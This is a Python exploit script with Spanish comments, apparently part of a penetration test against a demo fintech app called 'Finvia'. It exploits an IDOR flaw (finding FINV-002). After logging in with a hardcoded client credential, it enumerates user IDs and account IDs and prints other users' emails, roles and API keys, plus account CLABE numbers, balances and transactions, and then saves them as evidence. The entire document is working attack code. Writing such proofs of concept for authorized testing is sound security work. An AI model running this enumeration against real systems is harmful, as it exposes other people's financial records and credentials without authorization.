#!/usr/bin/env python3
"""
01_idor.py — Explotación de IDOR (FINV-002).  OWASP A01 / WSTG-ATHZ-04.
MITRE ATT&CK: T1190 (Exploit Public-Facing Application), T1087 (Account Discovery).

Como cliente legítimo de bajo privilegio (Ana, sub=1) se accede a datos de OTROS
clientes enumerando identificadores, sin ninguna verificación de propiedad.
"""
import requests
from comun import BASE_URL, guardar_evidencia, login, titulo


def main():
    titulo("FASE 1 · IDOR — acceso a datos de otros clientes (FINV-002)")
    token = login("ana.torres@cliente.finvia.mx", "Primavera2024")
    if not token:
        print("  [!] No se pudo iniciar sesión como Ana.")
        return
    h = {"Authorization": f"Bearer {token}"}
    print("  [+] Sesión como Ana (sub=1, cliente). Enumerando usuarios ajenos...\n")

    usuarios_robados = []
    for uid in range(1, 101):
        r = requests.get(f"{BASE_URL}/api/usuarios/{uid}", headers=h, timeout=4)
        if r.status_code == 200:
            j = r.json()
            marca = "  <-- RECURSO AJENO" if uid != 1 else "  (propio)"
            print(f"    usuario {uid:>3}: {j['email']:40} rol={j['rol']:7} "
                  f"api_key={j['api_key']}{marca}")
            usuarios_robados.append(j)

    print("\n  [+] Enumerando transacciones de cuentas ajenas...\n")
    cuentas_robadas = []
    for cid in range(1001, 1100):
        r = requests.get(f"{BASE_URL}/api/cuentas/{cid}/transacciones", headers=h, timeout=4)
        if r.status_code == 200:
            j = r.json()
            print(f"    cuenta {cid}: CLABE {j['clabe']} saldo ${j['saldo']} "
                  f"({len(j['transacciones'])} movimientos)")
            cuentas_robadas.append(j)

    print(f"\n  [RESULTADO] {len(usuarios_robados)} usuarios y {len(cuentas_robadas)} "
          f"cuentas accesibles desde una cuenta de cliente básica.")
    guardar_evidencia("idor_FINV-002",
                      {"actor": "Ana (sub=1)", "usuarios_expuestos": usuarios_robados,
                       "cuentas_expuestas": cuentas_robadas})


if __name__ == "__main__":
    main()
